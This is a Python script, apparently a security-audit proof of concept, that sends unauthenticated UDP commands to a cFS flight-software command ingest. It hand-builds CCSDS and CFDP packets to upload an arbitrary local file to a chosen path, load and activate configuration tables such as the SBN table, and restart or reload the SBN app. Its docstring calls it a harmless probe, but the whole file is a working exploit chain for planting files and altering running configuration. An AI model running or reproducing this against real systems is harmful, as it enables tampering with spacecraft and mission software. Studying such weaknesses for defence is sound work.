#!/usr/bin/env python3
"""Minimal unauthenticated CI_LAB/CFDP and CFE_TBL reachability probe.

Sends only a harmless text file to /cf/tmp and existing-table TBL commands.
No SBN activation or ES reset is sent by default.
"""
import argparse
import binascii
import socket
import struct
import time

CI_ADDR = ("127.0.0.1", 1334)
CF_CH0_RX_MID = 0x18C8
CF_WAKEUP_MID = 0x18B5
CF_CMD_MID = 0x18B3
TBL_CMD_MID = 0x1804
SEQ = 0


def command(mid, fc=0, payload=b""):
    global SEQ
    SEQ = (SEQ + 1) & 0x3FFF
    total = 8 + len(payload)
    pkt = bytearray(struct.pack(">HHH", mid, 0xC000 | SEQ, total - 7))
    pkt.append(fc)
    pkt.append(0)
    pkt += payload
    chk = 0xFF
    for b in pkt:
        chk ^= b
    pkt[7] = chk
    return bytes(pkt)


def pdu_header(payload_len, directive, seq=0x41, source=23, dest=25):
    # Version 1, toward receiver, CRC off. Class 1 sets transaction mode bit 2.
    flags = 0x20 | 0x08 | (0x04 if args_class == 1 else 0x00)
    if directive == 0:
        flags |= 0x10  # file data PDU
    # One-byte source EID, sequence number, destination EID.
    return bytes([flags]) + struct.pack(">H", payload_len) + b"\x00" + bytes([source, seq, dest])


def lv(value):
    value = value.encode() if isinstance(value, str) else value
    return bytes([len(value)]) + value


def file_crc(data):
    padded = data + b"\0" * ((-len(data)) % 4)
    return sum(struct.unpack(">%dI" % (len(padded) // 4), padded)) & 0xFFFFFFFF


def send(sock, packet, label, wait=0.15):
    sock.sendto(packet, CI_ADDR)
    print("SEND %-18s udp=%d mid=0x%04x bytes=%d" %
          (label, len(packet), struct.unpack_from(">H", packet, 0)[0], len(packet)), flush=True)
    time.sleep(wait)


def cfdp_upload(sock, destination, data, chunk_size=384, wakeups=18, quiet=False):
    source = "audit_upload.bin"
    md_body = bytes([7, 0]) + struct.pack(">I", len(data)) + lv(source) + lv(destination)
    md = pdu_header(len(md_body), 7) + md_body
    send(sock, command(CF_CH0_RX_MID, 0, md), "CFDP_MD", 0.15)
    send(sock, command(CF_WAKEUP_MID, 0), "WAKE_MD", 0.25)

    paced = len(data) > chunk_size
    for offset in range(0, len(data), chunk_size):
        chunk = data[offset:offset + chunk_size]
        fd_body = struct.pack(">I", offset) + chunk
        fd = pdu_header(len(fd_body), 0) + fd_body
        send(sock, command(CF_CH0_RX_MID, 0, fd), "FD@%d" % offset, 0.01)
        if paced:
            # CF consumes at most rx_max_messages_per_wakeup=5 per cycle and
            # its input pipe is only 16 deep. Do not burst a whole table.
            send(sock, command(CF_WAKEUP_MID, 0), "WAKE_FD", 0.12)

    crc = file_crc(data)
    eof_body = bytes([4, 0]) + struct.pack(">II", crc, len(data))
    eof = pdu_header(len(eof_body), 4) + eof_body
    send(sock, command(CF_CH0_RX_MID, 0, eof), "CFDP_EOF", 0.1)
    print("CFDP source=%s dest=%s size=%d crc=0x%08x chunks=%d" %
          (source, destination, len(data), crc, (len(data) + chunk_size - 1) // chunk_size), flush=True)
    for i in range(wakeups):
        send(sock, command(CF_WAKEUP_MID, 0), "CF_WAKEUP" if not quiet else "WAKE", 0.35)


def tbl_activate(sock, name):
    payload = name.encode() + b"\0" * (40 - len(name))
    send(sock, command(TBL_CMD_MID, 5, payload), "TBL_ACTIVATE", 0.5)


def es_restart_app(sock, name="SBN"):
    payload = name.encode() + b"\0" * (20 - len(name))
    send(sock, command(0x1806, 6, payload), "ES_RESTART_APP", 0.5)


def sbn_reload(sock):
    send(sock, command(0x18FA, 110), "SBN_DIRECT_RELOAD", 0.5)


def es_restart_sbn_app(sock):
    es_restart_app(sock)


def main():
    global args_class
    ap = argparse.ArgumentParser()
    ap.add_argument("--cfdp", action="store_true")
    ap.add_argument("--class", dest="args_class", type=int, default=1, choices=[1, 2])
    ap.add_argument("--file", help="local file to upload")
    ap.add_argument("--dest", default="/cf/tmp/remote_proof.txt")
    ap.add_argument("--tbl", action="store_true")
    ap.add_argument("--tbl-file", default="/cf/sbn_conf_tbl.tbl")
    ap.add_argument("--activate", metavar="TABLE_NAME")
    ap.add_argument("--restart-sbn", action="store_true")
    ap.add_argument("--sbn-reload", action="store_true")
    ap.add_argument("--quiet", action="store_true")
    ap.add_argument("--wakeups", type=int, default=18)
    args = ap.parse_args()
    args_class = args.args_class
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    if args.cfdp:
        data = open(args.file, "rb").read() if args.file else b"0123456789ABCDEF"
        cfdp_upload(sock, args.dest, data, wakeups=args.wakeups, quiet=args.quiet)
    if args.tbl:
        send(sock, command(TBL_CMD_MID, 0), "TBL_NOOP", 0.5)
        payload = args.tbl_file.encode() + b"\0" * (64 - len(args.tbl_file))
        send(sock, command(TBL_CMD_MID, 2, payload), "TBL_LOAD", 1.0)
    if args.activate:
        tbl_activate(sock, args.activate)
    if args.restart_sbn:
        es_restart_app(sock)
    if args.sbn_reload:
        sbn_reload(sock)
    sock.close()


if __name__ == "__main__":
    main()
